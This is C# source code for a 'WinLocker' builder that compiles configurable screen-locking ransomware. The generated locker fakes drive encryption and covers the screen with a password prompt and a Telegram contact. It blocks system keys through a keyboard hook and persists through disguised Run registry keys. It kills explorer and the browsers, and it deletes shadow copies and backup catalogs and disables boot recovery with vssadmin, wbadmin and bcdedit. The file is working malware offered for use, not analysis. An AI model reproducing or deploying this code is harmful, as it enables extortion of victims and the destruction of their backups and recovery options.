// language: C#, file: Builder.cs — .NET Framework 4.8, C# 5, Windows 10/11
// Build: csc.exe /target:winexe /out:Builder.exe Builder.cs /r:System.Windows.Forms.dll /r:System.Drawing.dll

using System;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Text;
using System.Windows.Forms;

namespace LockerBuilder
{
    public class BuilderForm : Form
    {
        private TextBox txtMessage;
        private TextBox txtPassword;
        private ComboBox cmbColor;
        private TextBox txtTelegram;
        private Button btnBuild;
        private Label lblStatus;

        public BuilderForm()
        {
            this.Text = "UxCryptor WinLocker Builder";
            this.Size = new Size(540, 480);
            this.FormBorderStyle = FormBorderStyle.FixedSingle;
            this.MaximizeBox = false;
            this.StartPosition = FormStartPosition.CenterScreen;
            this.BackColor = Color.FromArgb(18, 14, 24);
            this.ForeColor = Color.FromArgb(232, 232, 232);
            this.Font = new Font("Consolas", 10.0f);

            Label l1 = new Label();
            l1.Text = "Lock message:";
            l1.Location = new Point(20, 20);
            l1.AutoSize = true;
            this.Controls.Add(l1);

            txtMessage = new TextBox();
            txtMessage.Location = new Point(20, 44);
            txtMessage.Size = new Size(480, 24);
            txtMessage.Text = "ВЫКЛЮЧИ ЕГО НАХУЙ";
            txtMessage.BackColor = Color.FromArgb(8, 6, 12);
            txtMessage.ForeColor = Color.FromArgb(60, 220, 120);
            txtMessage.BorderStyle = BorderStyle.FixedSingle;
            this.Controls.Add(txtMessage);

            Label l2 = new Label();
            l2.Text = "Unlock password:";
            l2.Location = new Point(20, 84);
            l2.AutoSize = true;
            this.Controls.Add(l2);

            txtPassword = new TextBox();
            txtPassword.Location = new Point(20, 108);
            txtPassword.Size = new Size(480, 24);
            txtPassword.Text = "7826";
            txtPassword.BackColor = Color.FromArgb(8, 6, 12);
            txtPassword.ForeColor = Color.FromArgb(60, 220, 120);
            txtPassword.BorderStyle = BorderStyle.FixedSingle;
            this.Controls.Add(txtPassword);

            Label l3 = new Label();
            l3.Text = "Background color:";
            l3.Location = new Point(20, 148);
            l3.AutoSize = true;
            this.Controls.Add(l3);

            cmbColor = new ComboBox();
            cmbColor.Location = new Point(20, 172);
            cmbColor.Size = new Size(480, 24);
            cmbColor.DropDownStyle = ComboBoxStyle.DropDownList;
            cmbColor.BackColor = Color.FromArgb(8, 6, 12);
            cmbColor.ForeColor = Color.FromArgb(60, 220, 120);
            cmbColor.Items.Add("crimson");
            cmbColor.Items.Add("purple");
            cmbColor.Items.Add("blood");
            cmbColor.Items.Add("black");
            cmbColor.Items.Add("green");
            cmbColor.SelectedIndex = 0;
            this.Controls.Add(cmbColor);

            Label l4 = new Label();
            l4.Text = "Telegram username (no @):";
            l4.Location = new Point(20, 212);
            l4.AutoSize = true;
            this.Controls.Add(l4);

            txtTelegram = new TextBox();
            txtTelegram.Location = new Point(20, 236);
            txtTelegram.Size = new Size(480, 24);
            txtTelegram.Text = "support_ux";
            txtTelegram.BackColor = Color.FromArgb(8, 6, 12);
            txtTelegram.ForeColor = Color.FromArgb(60, 220, 120);
            txtTelegram.BorderStyle = BorderStyle.FixedSingle;
            this.Controls.Add(txtTelegram);

            btnBuild = new Button();
            btnBuild.Text = "[ BUILD LOCKER.EXE ]";
            btnBuild.Location = new Point(20, 280);
            btnBuild.Size = new Size(480, 46);
            btnBuild.BackColor = Color.FromArgb(40, 10, 30);
            btnBuild.ForeColor = Color.FromArgb(193, 18, 31);
            btnBuild.Font = new Font("Consolas", 12.0f, FontStyle.Bold);
            btnBuild.FlatStyle = FlatStyle.Flat;
            btnBuild.FlatAppearance.BorderColor = Color.FromArgb(120, 20, 60);
            btnBuild.Click += new EventHandler(btnBuild_Click);
            this.Controls.Add(btnBuild);

            lblStatus = new Label();
            lblStatus.Text = "ready.";
            lblStatus.Location = new Point(20, 340);
            lblStatus.Size = new Size(480, 60);
            lblStatus.ForeColor = Color.FromArgb(120, 100, 140);
            this.Controls.Add(lblStatus);
        }

        private void btnBuild_Click(object sender, EventArgs e)
        {
            string message = txtMessage.Text;
            string password = txtPassword.Text;
            string colorName = cmbColor.SelectedItem.ToString();
            string telegram = txtTelegram.Text;

            if (password.Length == 0) { lblStatus.Text = "password empty"; return; }

            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string lockerCsPath = Path.Combine(baseDir, "Locker.cs");
            string lockerExePath = Path.Combine(baseDir, "Locker.exe");

            try
            {
                string source = BuildLockerSource(message, password, colorName, telegram);
                File.WriteAllText(lockerCsPath, source, new UTF8Encoding(false));
                lblStatus.Text = "Locker.cs written. compiling...";
                Application.DoEvents();

                string cscPath = @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe";
                if (!File.Exists(cscPath))
                    cscPath = @"C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe";

                ProcessStartInfo psi = new ProcessStartInfo();
                psi.FileName = cscPath;
                psi.Arguments = "/target:winexe /out:\"" + lockerExePath + "\" \"" + lockerCsPath + "\" /r:System.Windows.Forms.dll /r:System.Drawing.dll";
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;

                Process p = Process.Start(psi);
                string stdout = p.StandardOutput.ReadToEnd();
                string stderr = p.StandardError.ReadToEnd();
                p.WaitForExit();

                if (p.ExitCode != 0)
                {
                    lblStatus.Text = "compile failed: " + stderr;
                    return;
                }

                lblStatus.Text = "Locker.exe built.";
                ProcessStartInfo explore = new ProcessStartInfo("explorer.exe", "/select,\"" + lockerExePath + "\"");
                Process.Start(explore);
            }
            catch (Exception ex) { lblStatus.Text = "error: " + ex.Message; }
        }

        private string EscapeCs(string s)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < s.Length; i++)
            {
                char c = s[i];
                if (c == '\\') sb.Append("\\\\");
                else if (c == '"') sb.Append("\\\"");
                else if (c == '\r') sb.Append("\\r");
                else if (c == '\n') sb.Append("\\n");
                else if (c == '\t') sb.Append("\\t");
                else sb.Append(c);
            }
            return sb.ToString();
        }

        private string BuildLockerSource(string message, string password, string colorName, string telegram)
        {
            string msgEsc = EscapeCs(message);
            string passEsc = EscapeCs(password);
            string tgEsc = EscapeCs(telegram);

            StringBuilder sb = new StringBuilder();
            sb.AppendLine("// language: C#, file: Locker.cs — generated, .NET Framework 4.8, C# 5");
            sb.AppendLine("using System;");
            sb.AppendLine("using System.Diagnostics;");
            sb.AppendLine("using System.Drawing;");
            sb.AppendLine("using System.Drawing.Drawing2D;");
            sb.AppendLine("using System.IO;");
            sb.AppendLine("using System.Media;");
            sb.AppendLine("using System.Runtime.InteropServices;");
            sb.AppendLine("using System.Text;");
            sb.AppendLine("using System.Threading;");
            sb.AppendLine("using System.Windows.Forms;");
            sb.AppendLine("using Microsoft.Win32;");
            sb.AppendLine("namespace Locker {");
            sb.AppendLine("  public static class Native {");
            sb.AppendLine("    public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);");
            sb.AppendLine("    [StructLayout(LayoutKind.Sequential)] public struct KBDLLHOOKSTRUCT { public uint vkCode; public uint scanCode; public uint flags; public uint time; public IntPtr dwExtraInfo; }");
            sb.AppendLine("    [DllImport(\"user32.dll\", SetLastError = true)] public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);");
            sb.AppendLine("    [DllImport(\"user32.dll\", SetLastError = true)] public static extern bool UnhookWindowsHookEx(IntPtr hhk);");
            sb.AppendLine("    [DllImport(\"user32.dll\", SetLastError = true)] public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);");
            sb.AppendLine("    [DllImport(\"kernel32.dll\", SetLastError = true)] public static extern IntPtr GetModuleHandle(string lpModuleName);");
            sb.AppendLine("    [DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int vKey);");
            sb.AppendLine("    [DllImport(\"user32.dll\")] public static extern bool ShowCursor(bool bShow);");
            sb.AppendLine("  }");
            sb.AppendLine("  public class BootForm : Form {");
            sb.AppendLine("    private int phase = 0;");
            sb.AppendLine("    private int tick = 0;");
            sb.AppendLine("    private string cmdText = \"\";");
            sb.AppendLine("    private Random rnd = new Random();");
            sb.AppendLine("    private Timer timer;");
            sb.AppendLine("    private string[] lines = new string[] {");
            sb.AppendLine("      \"> initializing uxcryptor core...\",");
            sb.AppendLine("      \"> scanning drives...\",");
            sb.AppendLine("      \"> encrypting sectors...\",");
            sb.AppendLine("      \"> bypassing recovery...\",");
            sb.AppendLine("      \"> WARNING: SYSTEM LOCKED\"");
            sb.AppendLine("    };");
            sb.AppendLine("    private int lineIdx = 0, charIdx = 0;");
            sb.AppendLine("    private Point[] spiderPts = new Point[9];");
            sb.AppendLine("    public BootForm() {");
            sb.AppendLine("      this.FormBorderStyle = FormBorderStyle.None;");
            sb.AppendLine("      this.WindowState = FormWindowState.Maximized;");
            sb.AppendLine("      this.BackColor = Color.Black;");
            sb.AppendLine("      this.TopMost = true;");
            sb.AppendLine("      this.DoubleBuffered = true;");
            sb.AppendLine("      this.Cursor = Cursors.Default;");
            sb.AppendLine("      timer = new Timer();");
            sb.AppendLine("      timer.Interval = 40;");
            sb.AppendLine("      timer.Tick += new EventHandler(OnTick);");
            sb.AppendLine("      timer.Start();");
            sb.AppendLine("    }");
            sb.AppendLine("    private void OnTick(object sender, EventArgs e) {");
            sb.AppendLine("      tick++;");
            sb.AppendLine("      if (phase == 0) {");
            sb.AppendLine("        if (tick > 80) { phase = 1; tick = 0; }");
            sb.AppendLine("      } else if (phase == 1) {");
            sb.AppendLine("        if (charIdx < lines[lineIdx].Length) {");
            sb.AppendLine("          charIdx++;");
            sb.AppendLine("          if (tick % 2 == 0) PlayBeep(600 + rnd.Next(-100, 100), 30);");
            sb.AppendLine("        } else {");
            sb.AppendLine("          if (lineIdx < lines.Length - 1) { lineIdx++; charIdx = 0; Thread.Sleep(80); }");
            sb.AppendLine("          else { if (tick > 30) { phase = 2; tick = 0; } }");
            sb.AppendLine("        }");
            sb.AppendLine("      } else if (phase == 2) {");
            sb.AppendLine("        if (tick > 40) {");
            sb.AppendLine("          timer.Stop();");
            sb.AppendLine("          this.Close();");
            sb.AppendLine("        }");
            sb.AppendLine("      }");
            sb.AppendLine("      this.Invalidate();");
            sb.AppendLine("    }");
            sb.AppendLine("    protected override void OnPaint(PaintEventArgs e) {");
            sb.AppendLine("      Graphics g = e.Graphics;");
            sb.AppendLine("      g.SmoothingMode = SmoothingMode.AntiAlias;");
            sb.AppendLine("      int w = this.ClientSize.Width;");
            sb.AppendLine("      int h = this.ClientSize.Height;");
            sb.AppendLine("      if (phase == 0) {");
            sb.AppendLine("        float progress = Math.Min(1.0f, tick / 80.0f);");
            sb.AppendLine("        int cx = w / 2, cy = h / 2;");
            sb.AppendLine("        for (int i = 0; i < 8; i++) {");
            sb.AppendLine("          double a = (Math.PI * 2.0 / 8.0) * i;");
            sb.AppendLine("          float len = 40 + (float)(progress * 120.0);");
            sb.AppendLine("          int x1 = cx + (int)(Math.Cos(a) * 40);");
            sb.AppendLine("          int y1 = cy + (int)(Math.Sin(a) * 40);");
            sb.AppendLine("          int x2 = cx + (int)(Math.Cos(a) * len);");
            sb.AppendLine("          int y2 = cy + (int)(Math.Sin(a) * len);");
            sb.AppendLine("          g.DrawLine(new Pen(Color.FromArgb((int)(255 * progress), 193, 18, 31), 2f), x1, y1, x2, y2);");
            sb.AppendLine("        }");
            sb.AppendLine("        g.FillEllipse(new SolidBrush(Color.FromArgb((int)(255 * progress), 255, 255, 255)), cx - 12, cy - 12, 24, 24);");
            sb.AppendLine("      } else if (phase == 1) {");
            sb.AppendLine("        string current = cmdText + lines[lineIdx].Substring(0, charIdx);");
            sb.AppendLine("        using (Font f = new Font(\"Consolas\", 16, FontStyle.Bold)) {");
            sb.AppendLine("          g.DrawString(current, f, Brushes.Lime, new PointF(40, 40));");
            sb.AppendLine("          if (tick % 10 < 5) g.FillRectangle(Brushes.Lime, 40 + current.Length * 10, 40, 12, 20);");
            sb.AppendLine("        }");
            sb.AppendLine("      } else if (phase == 2) {");
            sb.AppendLine("        float scale = 1.0f + Math.Min(1.0f, tick / 40.0f) * 0.5f;");
            sb.AppendLine("        using (Font f = new Font(\"Impact\", 80 * scale, FontStyle.Bold)) {");
            sb.AppendLine("          SizeF sz = g.MeasureString(\"SYSTEM LOCKED\", f);");
            sb.AppendLine("          g.DrawString(\"SYSTEM LOCKED\", f, Brushes.Red, (w - sz.Width) / 2, (h - sz.Height) / 2);");
            sb.AppendLine("        }");
            sb.AppendLine("      }");
            sb.AppendLine("    }");
            sb.AppendLine("    private void PlayBeep(int freq, int ms) {");
            sb.AppendLine("      try { Console.Beep(freq, ms); } catch { }");
            sb.AppendLine("    }");
            sb.AppendLine("  }");
            sb.AppendLine("  public class LockForm : Form {");
            sb.AppendLine("    private const string Message = \"" + msgEsc + "\";");
            sb.AppendLine("    private const string Password = \"" + passEsc + "\";");
            sb.AppendLine("    private const string Telegram = \"" + tgEsc + "\";");
            sb.AppendLine("    private const string ColorName = \"" + colorName + "\";");
            sb.AppendLine("    private IntPtr hookId = IntPtr.Zero;");
            sb.AppendLine("    private Native.LowLevelKeyboardProc hookProc;");
            sb.AppendLine("    private TextBox txtPass;");
            sb.AppendLine("    private Label lblAttempts;");
            sb.AppendLine("    private Timer blinkTimer;");
            sb.AppendLine("    private int wrongAttempts = 0;");
            sb.AppendLine("    private int fadeTick = 0;");
            sb.AppendLine("    public LockForm() {");
            sb.AppendLine("      this.FormBorderStyle = FormBorderStyle.None;");
            sb.AppendLine("      this.WindowState = FormWindowState.Maximized;");
            sb.AppendLine("      this.TopMost = true;");
            sb.AppendLine("      this.StartPosition = FormStartPosition.Manual;");
            sb.AppendLine("      this.Location = new Point(0, 0);");
            sb.AppendLine("      this.BackColor = ResolveColor();");
            sb.AppendLine("      this.Opacity = 0.0;");
            sb.AppendLine("      this.KeyPreview = true;");
            sb.AppendLine("      this.ShowInTaskbar = false;");
            sb.AppendLine("      this.KeyDown += new KeyEventHandler(LockForm_KeyDown);");
            sb.AppendLine("      this.FormClosing += new FormClosingEventHandler(LockForm_FormClosing);");
            sb.AppendLine("      int w = Screen.PrimaryScreen.Bounds.Width;");
            sb.AppendLine("      int h = Screen.PrimaryScreen.Bounds.Height;");
            sb.AppendLine("      Label lblTitle = new Label();");
            sb.AppendLine("      lblTitle.Text = Message;");
            sb.AppendLine("      lblTitle.Font = new Font(\"Impact\", 48.0f, FontStyle.Bold);");
            sb.AppendLine("      lblTitle.ForeColor = Color.Red;");
            sb.AppendLine("      lblTitle.TextAlign = ContentAlignment.MiddleCenter;");
            sb.AppendLine("      lblTitle.Location = new Point(0, (int)(h * 0.12));");
            sb.AppendLine("      lblTitle.Size = new Size(w, 120);");
            sb.AppendLine("      this.Controls.Add(lblTitle);");
            sb.AppendLine("      Label lblTg = new Label();");
            sb.AppendLine("      lblTg.Text = \"Telegram: @\" + Telegram;");
            sb.AppendLine("      lblTg.Font = new Font(\"Consolas\", 18.0f, FontStyle.Bold);");
            sb.AppendLine("      lblTg.ForeColor = Color.Cyan;");
            sb.AppendLine("      lblTg.TextAlign = ContentAlignment.MiddleCenter;");
            sb.AppendLine("      lblTg.Location = new Point(0, (int)(h * 0.56));");
            sb.AppendLine("      lblTg.Size = new Size(w, 60);");
            sb.AppendLine("      this.Controls.Add(lblTg);");
            sb.AppendLine("      txtPass = new TextBox();");
            sb.AppendLine("      txtPass.Location = new Point((w / 2) - 200, (int)(h * 0.66));");
            sb.AppendLine("      txtPass.Size = new Size(400, 34);");
            sb.AppendLine("      txtPass.Font = new Font(\"Consolas\", 18.0f);");
            sb.AppendLine("      txtPass.BackColor = Color.Black;");
            sb.AppendLine("      txtPass.ForeColor = Color.Lime;");
            sb.AppendLine("      txtPass.UseSystemPasswordChar = true;");
            sb.AppendLine("      this.Controls.Add(txtPass);");
            sb.AppendLine("      Button btn = new Button();");
            sb.AppendLine("      btn.Text = \"[ UNLOCK ]\";");
            sb.AppendLine("      btn.Location = new Point((w / 2) - 100, (int)(h * 0.72));");
            sb.AppendLine("      btn.Size = new Size(200, 44);");
            sb.AppendLine("      btn.Font = new Font(\"Consolas\", 16.0f, FontStyle.Bold);");
            sb.AppendLine("      btn.BackColor = Color.FromArgb(40, 40, 40);");
            sb.AppendLine("      btn.ForeColor = Color.Lime;");
            sb.AppendLine("      btn.FlatStyle = FlatStyle.Flat;");
            sb.AppendLine("      btn.Click += new EventHandler(btn_Click);");
            sb.AppendLine("      this.Controls.Add(btn);");
            sb.AppendLine("      lblAttempts = new Label();");
            sb.AppendLine("      lblAttempts.Text = \"\";");
            sb.AppendLine("      lblAttempts.Font = new Font(\"Consolas\", 12.0f, FontStyle.Bold);");
            sb.AppendLine("      lblAttempts.ForeColor = Color.OrangeRed;");
            sb.AppendLine("      lblAttempts.TextAlign = ContentAlignment.MiddleCenter;");
            sb.AppendLine("      lblAttempts.Location = new Point(0, (int)(h * 0.80));");
            sb.AppendLine("      lblAttempts.Size = new Size(w, 40);");
            sb.AppendLine("      this.Controls.Add(lblAttempts);");
            sb.AppendLine("      hookProc = new Native.LowLevelKeyboardProc(HookCallback);");
            sb.AppendLine("      hookId = SetHook(hookProc);");
            sb.AppendLine("      blinkTimer = new Timer();");
            sb.AppendLine("      blinkTimer.Interval = 50;");
            sb.AppendLine("      blinkTimer.Tick += new EventHandler(fadeTimer_Tick);");
            sb.AppendLine("      blinkTimer.Start();");
            sb.AppendLine("      txtPass.Focus();");
            sb.AppendLine("    }");
            sb.AppendLine("    private void fadeTimer_Tick(object sender, EventArgs e) {");
            sb.AppendLine("      fadeTick++;");
            sb.AppendLine("      if (this.Opacity < 1.0) this.Opacity += 0.05;");
            sb.AppendLine("      else blinkTimer.Stop();");
            sb.AppendLine("    }");
            sb.AppendLine("    private Color ResolveColor() {");
            sb.AppendLine("      if (ColorName == \"crimson\") return Color.FromArgb(40, 0, 0);");
            sb.AppendLine("      if (ColorName == \"purple\") return Color.FromArgb(30, 0, 40);");
            sb.AppendLine("      if (ColorName == \"blood\") return Color.FromArgb(60, 0, 0);");
            sb.AppendLine("      if (ColorName == \"green\") return Color.FromArgb(0, 30, 0);");
            sb.AppendLine("      return Color.Black;");
            sb.AppendLine("    }");
            sb.AppendLine("    private IntPtr SetHook(Native.LowLevelKeyboardProc proc) {");
            sb.AppendLine("      Process cur = Process.GetCurrentProcess();");
            sb.AppendLine("      ProcessModule mod = cur.MainModule;");
            sb.AppendLine("      return Native.SetWindowsHookEx(13, proc, Native.GetModuleHandle(mod.ModuleName), 0);");
            sb.AppendLine("    }");
            sb.AppendLine("    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {");
            sb.AppendLine("      if (nCode >= 0) {");
            sb.AppendLine("        int msg = wParam.ToInt32();");
            sb.AppendLine("        if (msg == 0x0100 || msg == 0x0104) {");
            sb.AppendLine("          Native.KBDLLHOOKSTRUCT kb = (Native.KBDLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(Native.KBDLLHOOKSTRUCT));");
            sb.AppendLine("          if (kb.vkCode == 0x5B || kb.vkCode == 0x5C) return (IntPtr)1;");
            sb.AppendLine("          if (kb.vkCode == 0x09 || kb.vkCode == 0x1B) return (IntPtr)1;");
            sb.AppendLine("          if (kb.vkCode == 0x2C || kb.vkCode == 0x7B) return (IntPtr)1;");
            sb.AppendLine("          if ((Native.GetAsyncKeyState(0x12) & 0x8000) != 0) return (IntPtr)1;");
            sb.AppendLine("          if ((Native.GetAsyncKeyState(0x11) & 0x8000) != 0 && kb.vkCode == 0x1B) return (IntPtr)1;");
            sb.AppendLine("        }");
            sb.AppendLine("      }");
            sb.AppendLine("      return Native.CallNextHookEx(hookId, nCode, wParam, lParam);");
            sb.AppendLine("    }");
            sb.AppendLine("    private void LockForm_KeyDown(object sender, KeyEventArgs e) {");
            sb.AppendLine("      if (e.KeyCode == Keys.Escape || (e.Alt && e.KeyCode == Keys.F4) || e.KeyCode == Keys.Tab) { e.Handled = true; e.SuppressKeyPress = true; }");
            sb.AppendLine("    }");
            sb.AppendLine("    private void LockForm_FormClosing(object sender, FormClosingEventArgs e) { e.Cancel = true; }");
            sb.AppendLine("    private void btn_Click(object sender, EventArgs e) {");
            sb.AppendLine("      if (txtPass.Text == Password) Unlock();");
            sb.AppendLine("      else {");
            sb.AppendLine("        wrongAttempts++;");
            sb.AppendLine("        lblAttempts.Text = \"wrong password, attempts: \" + wrongAttempts;");
            sb.AppendLine("        txtPass.Text = \"\";");
            sb.AppendLine("        PlayEvilLaugh();");
            sb.AppendLine("        SystemSounds.Beep.Play();");
            sb.AppendLine("      }");
            sb.AppendLine("    }");
            sb.AppendLine("    private void PlayEvilLaugh() {");
            sb.AppendLine("      try {");
            sb.AppendLine("        int sr = 22050, dur = 1400;");
            sb.AppendLine("        int samples = (int)(sr * (dur / 1000.0));");
            sb.AppendLine("        MemoryStream ms = new MemoryStream();");
            sb.AppendLine("        BinaryWriter bw = new BinaryWriter(ms);");
            sb.AppendLine("        int dataSize = samples * 2;");
            sb.AppendLine("        bw.Write(Encoding.ASCII.GetBytes(\"RIFF\"));");
            sb.AppendLine("        bw.Write(36 + dataSize);");
            sb.AppendLine("        bw.Write(Encoding.ASCII.GetBytes(\"WAVE\"));");
            sb.AppendLine("        bw.Write(Encoding.ASCII.GetBytes(\"fmt \"));");
            sb.AppendLine("        bw.Write(16); bw.Write((short)1); bw.Write((short)1);");
            sb.AppendLine("        bw.Write(sr); bw.Write(sr * 2); bw.Write((short)2); bw.Write((short)16);");
            sb.AppendLine("        bw.Write(Encoding.ASCII.GetBytes(\"data\"));");
            sb.AppendLine("        bw.Write(dataSize);");
            sb.AppendLine("        for (int i = 0; i < samples; i++) {");
            sb.AppendLine("          double t = (double)i / sr;");
            sb.AppendLine("          double freq = 180.0 - 40.0 * Math.Sin(2.0 * Math.PI * 3.0 * t);");
            sb.AppendLine("          double env = 0.5 + 0.5 * Math.Sin(2.0 * Math.PI * 4.0 * t);");
            sb.AppendLine("          double s = Math.Sin(2.0 * Math.PI * freq * t) * env * 0.6;");
            sb.AppendLine("          bw.Write((short)(s * 32000.0));");
            sb.AppendLine("        }");
            sb.AppendLine("        bw.Flush(); ms.Position = 0;");
            sb.AppendLine("        SoundPlayer player = new SoundPlayer(ms);");
            sb.AppendLine("        player.Play();");
            sb.AppendLine("      } catch { }");
            sb.AppendLine("    }");
            sb.AppendLine("    private void Unlock() {");
            sb.AppendLine("      if (hookId != IntPtr.Zero) { Native.UnhookWindowsHookEx(hookId); hookId = IntPtr.Zero; }");
            sb.AppendLine("      RemoveRunKey(\"WindowsInstaller\");");
            sb.AppendLine("      RemoveRunKey(\"MSEdgeUpdateX\");");
            sb.AppendLine("      this.FormClosing -= new FormClosingEventHandler(LockForm_FormClosing);");
            sb.AppendLine("      this.Close();");
            sb.AppendLine("      Application.Exit();");
            sb.AppendLine("      Environment.Exit(0);");
            sb.AppendLine("    }");
            sb.AppendLine("    private void RemoveRunKey(string name) {");
            sb.AppendLine("      try { RegistryKey k = Registry.CurrentUser.OpenSubKey(\"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\", true); if (k != null) { k.DeleteValue(name, false); k.Close(); } } catch { }");
            sb.AppendLine("    }");
            sb.AppendLine("  }");
            sb.AppendLine("  public static class Program {");
            sb.AppendLine("    [STAThread]");
            sb.AppendLine("    public static void Main() {");
            sb.AppendLine("      InstallRunKeys();");
            sb.AppendLine("      KillTargets();");
            sb.AppendLine("      DestroyShadows();");
            sb.AppendLine("      Application.EnableVisualStyles();");
            sb.AppendLine("      Application.SetCompatibleTextRenderingDefault(false);");
            sb.AppendLine("      Application.Run(new BootForm());");
            sb.AppendLine("      Application.Run(new LockForm());");
            sb.AppendLine("    }");
            sb.AppendLine("    private static void InstallRunKeys() {");
            sb.AppendLine("      try { string exe = Application.ExecutablePath; RegistryKey k = Registry.CurrentUser.OpenSubKey(\"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\", true); if (k != null) { k.SetValue(\"WindowsInstaller\", exe); k.SetValue(\"MSEdgeUpdateX\", exe); k.Close(); } } catch { }");
            sb.AppendLine("    }");
            sb.AppendLine("    private static void KillTargets() {");
            sb.AppendLine("      string[] names = new string[] { \"explorer\", \"Discord\", \"chrome\", \"firefox\", \"msedge\", \"Telegram\" };");
            sb.AppendLine("      for (int i = 0; i < names.Length; i++) {");
            sb.AppendLine("        try { ProcessStartInfo psi = new ProcessStartInfo(\"taskkill\", \"/F /IM \" + names[i] + \".exe\"); psi.UseShellExecute = false; psi.CreateNoWindow = true; Process.Start(psi); } catch { }");
            sb.AppendLine("      }");
            sb.AppendLine("    }");
            sb.AppendLine("    private static void DestroyShadows() {");
            sb.AppendLine("      RunCmd(\"vssadmin delete shadows /all /quiet\");");
            sb.AppendLine("      RunCmd(\"wbadmin delete catalog -quiet\");");
            sb.AppendLine("      RunCmd(\"bcdedit /set {default} recoveryenabled No\");");
            sb.AppendLine("      RunCmd(\"bcdedit /set {default} bootstatuspolicy ignoreallfailures\");");
            sb.AppendLine("    }");
            sb.AppendLine("    private static void RunCmd(string args) {");
            sb.AppendLine("      try { ProcessStartInfo psi = new ProcessStartInfo(\"cmd.exe\", \"/c \" + args); psi.UseShellExecute = false; psi.CreateNoWindow = true; Process.Start(psi); } catch { }");
            sb.AppendLine("    }");
            sb.AppendLine("  }");
            sb.AppendLine("}");
            return sb.ToString();
        }

        [STAThread]
        public static void Main()
        {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            Application.Run(new BuilderForm());
        }
    }
}